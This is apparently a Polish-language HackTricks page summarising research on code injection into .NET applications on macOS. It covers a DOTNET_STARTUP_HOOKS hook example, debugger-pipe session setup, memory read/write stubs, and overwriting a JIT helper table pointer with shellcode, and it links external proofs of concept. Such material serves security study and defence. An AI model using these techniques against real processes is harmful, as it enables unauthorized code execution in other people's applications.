# <span class="translation-source-anchor" id="macos-net-applications-injection"></span>Wstrzykiwanie do aplikacji .NET w systemie macOS

{{#include ../../../banners/hacktricks-training.md}}

**To podsumowanie wpisu [https://blog.xpnsec.com/macos-injection-via-third-party-frameworks/](https://blog.xpnsec.com/macos-injection-via-third-party-frameworks/). Sprawdź go, aby uzyskać więcej szczegółów!**<sup>[[1]](#references)</sup>

## `DOTNET_STARTUP_HOOKS`

Środowiska .NET Core 3.0 i nowsze obsługują zmienną środowiskową `DOTNET_STARTUP_HOOKS`. Każda ścieżka musi wskazywać zarządzany zestaw zawierający globalny typ `StartupHook` z metodą `public static void Initialize()`. Host ładuje zestawy i synchronicznie wywołuje ich inicjalizatory przed punktem wejścia aplikacji `Main`, co w połączeniu z kontrolą nad środowiskiem i możliwością odczytu biblioteki DLL daje bezpośrednią możliwość wykonywania kodu przed uruchomieniem aplikacji.<sup>[[2]](#references)</sup>

```csharp
// StartupHook.cs — compile as a class-library assembly.
using System.IO;

internal class StartupHook
{
    public static void Initialize()
    {
        File.WriteAllText("/tmp/dotnet-startup-hook-executed", "executed\n");
    }
}
```

```bash
dotnet new classlib -n StartupHookPayload -f net8.0
cp StartupHook.cs StartupHookPayload/Class1.cs
dotnet build StartupHookPayload -c Release

DOTNET_STARTUP_HOOKS="$PWD/StartupHookPayload/bin/Release/net8.0/StartupHookPayload.dll" \
  dotnet /path/to/TargetApplication.dll
```

Zestaw z procedurą hook musi być zgodny ze środowiskiem uruchomieniowym i zależnościami aplikacji. Ścieżki względne zawierające separatory katalogów są odrzucane; należy użyć ścieżki bezwzględnej lub nazwy zestawu, którą można rozpoznać w domyślnym kontekście ładowania. Procedury hook uruchamiane podczas startu są domyślnie wyłączone w aplikacjach poddanych przycinaniu, a niestandardowe hosty natywne mogą bezpośrednio przekazywać właściwości środowiska uruchomieniowego zamiast dziedziczyć je ze środowiska.<sup>[[2]](#references)</sup>

Mechanizmy uruchamiające aplikacje powinny usuwać `DOTNET_STARTUP_HOOKS`, uniemożliwiać niezaufanym podmiotom zapis do ścieżek aplikacji i współdzielonych zestawów oraz osobno testować wdrożenia samodzielne i poddane przycinaniu.

## Debugowanie .NET Core <a href="#net-core-debugging" id="net-core-debugging"></a>

### <span class="translation-source-anchor" id="establishing-a-debugging-session"></span>**Nawiązywanie sesji debugowania** <a href="#net-core-debugging" id="net-core-debugging"></a>

Obsługą komunikacji między debugerem a debugowanym procesem w .NET zajmuje się [**dbgtransportsession.cpp**](https://github.com/dotnet/runtime/blob/0633ecfb79a3b2f1e4c098d1dd0166bc1ae41739/src/coreclr/debug/shared/dbgtransportsession.cpp). Ten komponent konfiguruje dwa potoki nazwane dla każdego procesu .NET, jak pokazano w [dbgtransportsession.cpp#L127](https://github.com/dotnet/runtime/blob/0633ecfb79a3b2f1e4c098d1dd0166bc1ae41739/src/coreclr/debug/shared/dbgtransportsession.cpp#L127), które są inicjowane za pośrednictwem [twowaypipe.cpp#L27](https://github.com/dotnet/runtime/blob/0633ecfb79a3b2f1e4c098d1dd0166bc1ae41739/src/coreclr/debug/debug-pal/unix/twowaypipe.cpp#L27). Nazwy tych potoków mają sufiksy **`-in`** i **`-out`**.

W katalogu **`$TMPDIR`** użytkownika można znaleźć kolejki FIFO używane do debugowania aplikacji .NET.

[**DbgTransportSession::TransportWorker**](https://github.com/dotnet/runtime/blob/0633ecfb79a3b2f1e4c098d1dd0166bc1ae41739/src/coreclr/debug/shared/dbgtransportsession.cpp#L1259) odpowiada za obsługę komunikacji z debugerem. Aby rozpocząć nową sesję debugowania, debuger musi wysłać wiadomość przez potok `out`, rozpoczynając ją od struktury `MessageHeader` opisanej w kodzie źródłowym .NET:

```c
struct MessageHeader {
    MessageType   m_eType;        // Message type
    DWORD         m_cbDataBlock;  // Size of following data block (can be zero)
    DWORD         m_dwId;         // Message ID from sender
    DWORD         m_dwReplyId;    // Reply-to Message ID
    DWORD         m_dwLastSeenId; // Last seen Message ID by sender
    DWORD         m_dwReserved;   // Reserved for future (initialize to zero)
        union {
            struct {
                DWORD         m_dwMajorVersion;   // Requested/accepted protocol version
                DWORD         m_dwMinorVersion;
            } VersionInfo;
          ...
        } TypeSpecificData;
    BYTE          m_sMustBeZero[8];
}
```

Aby zażądać nowej sesji, strukturę tę wypełnia się w następujący sposób, ustawiając typ wiadomości na `MT_SessionRequest`, a wersję protokołu na bieżącą:

```c
static const DWORD kCurrentMajorVersion = 2;
static const DWORD kCurrentMinorVersion = 0;

// Configure the message type and version
sSendHeader.m_eType = MT_SessionRequest;
sSendHeader.TypeSpecificData.VersionInfo.m_dwMajorVersion = kCurrentMajorVersion;
sSendHeader.TypeSpecificData.VersionInfo.m_dwMinorVersion = kCurrentMinorVersion;
sSendHeader.m_cbDataBlock = sizeof(SessionRequestData);
```

Ten nagłówek jest następnie wysyłany do procesu docelowego za pomocą wywołania systemowego `write`, po czym przesyłana jest struktura `sessionRequestData` zawierająca identyfikator GUID sesji:

```c
write(wr, &sSendHeader, sizeof(MessageHeader));
memset(&sDataBlock.m_sSessionID, 9, sizeof(SessionRequestData));
write(wr, &sDataBlock, sizeof(SessionRequestData));
```

Operacja odczytu z potoku `out` potwierdza pomyślne lub nieudane nawiązanie sesji debugowania:

```c
read(rd, &sReceiveHeader, sizeof(MessageHeader));
```

## <span class="translation-source-anchor" id="reading-memory"></span>Odczytywanie pamięci

Po nawiązaniu sesji debugowania można odczytywać pamięć za pomocą typu wiadomości [`MT_ReadMemory`](https://github.com/dotnet/runtime/blob/f3a45a91441cf938765bafc795cbf4885cad8800/src/coreclr/src/debug/shared/dbgtransportsession.cpp#L1896). Szczegółowy opis funkcji readMemory przedstawia niezbędne kroki wysłania żądania odczytu i odebrania odpowiedzi:

```c
bool readMemory(void *addr, int len, unsigned char **output) {
// Allocation and initialization
...
// Write header and read response
...
// Read the memory from the debuggee
...
return true;
}
```

Pełny proof of concept (POC) jest dostępny [tutaj](https://gist.github.com/xpn/95eefc14918998853f6e0ab48d9f7b0b).

## <span class="translation-source-anchor" id="writing-memory"></span>Zapisywanie pamięci

Podobnie pamięć można zapisywać za pomocą funkcji `writeMemory`. Proces polega na ustawieniu typu komunikatu na `MT_WriteMemory`, określeniu adresu i długości danych, a następnie wysłaniu danych:

```c
bool writeMemory(void *addr, int len, unsigned char *input) {
// Increment IDs, set message type, and specify memory location
...
// Write header and data, then read the response
...
// Confirm memory write was successful
...
return true;
}
```

Powiązany POC jest dostępny [tutaj](https://gist.github.com/xpn/7c3040a7398808747e158a25745380a5).

## Wykonywanie kodu w .NET Core <a href="#net-core-code-execution" id="net-core-code-execution"></a>

Aby wykonać kod, należy znaleźć region pamięci z uprawnieniami rwx. Można to zrobić za pomocą polecenia vmmap -pages:

```bash
vmmap -pages [pid]
vmmap -pages 35829 | grep "rwx/rwx"
```

Konieczne jest znalezienie miejsca, w którym można nadpisać wskaźnik funkcji. W .NET Core można to zrobić, wybierając **Dynamic Function Table (DFT)**. Ta tabela, opisana w [`jithelpers.h`](https://github.com/dotnet/runtime/blob/6072e4d3a7a2a1493f514cdf4be75a3d56580e84/src/coreclr/src/inc/jithelpers.h), jest używana przez środowisko uruchomieniowe do obsługi funkcji pomocniczych kompilacji JIT.

W systemach x64 można użyć wyszukiwania sygnatur, aby znaleźć odwołanie do symbolu `_hlpDynamicFuncTable` w pliku `libcorclr.dll`.

Funkcja debugera `MT_GetDCB` dostarcza przydatnych informacji, w tym adres funkcji pomocniczej `m_helperRemoteStartAddr`, wskazujący lokalizację `libcorclr.dll` w pamięci procesu. Adres ten służy następnie do rozpoczęcia wyszukiwania DFT i nadpisania wskaźnika funkcji adresem kodu powłoki.

Pełny kod POC do wstrzykiwania do PowerShell jest dostępny [tutaj](https://gist.github.com/xpn/b427998c8b3924ab1d63c89d273734b6).

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Adam Chester (xpnsec) — wstrzykiwanie kodu w macOS za pomocą frameworków innych firm](https://blog.xpnsec.com/macos-injection-via-third-party-frameworks/)
- [2] [Projektowanie haka uruchomieniowego hosta środowiska .NET](https://github.com/dotnet/runtime/blob/main/docs/design/features/host-startup-hook.md)

{{#include ../../../banners/hacktricks-training.md}}
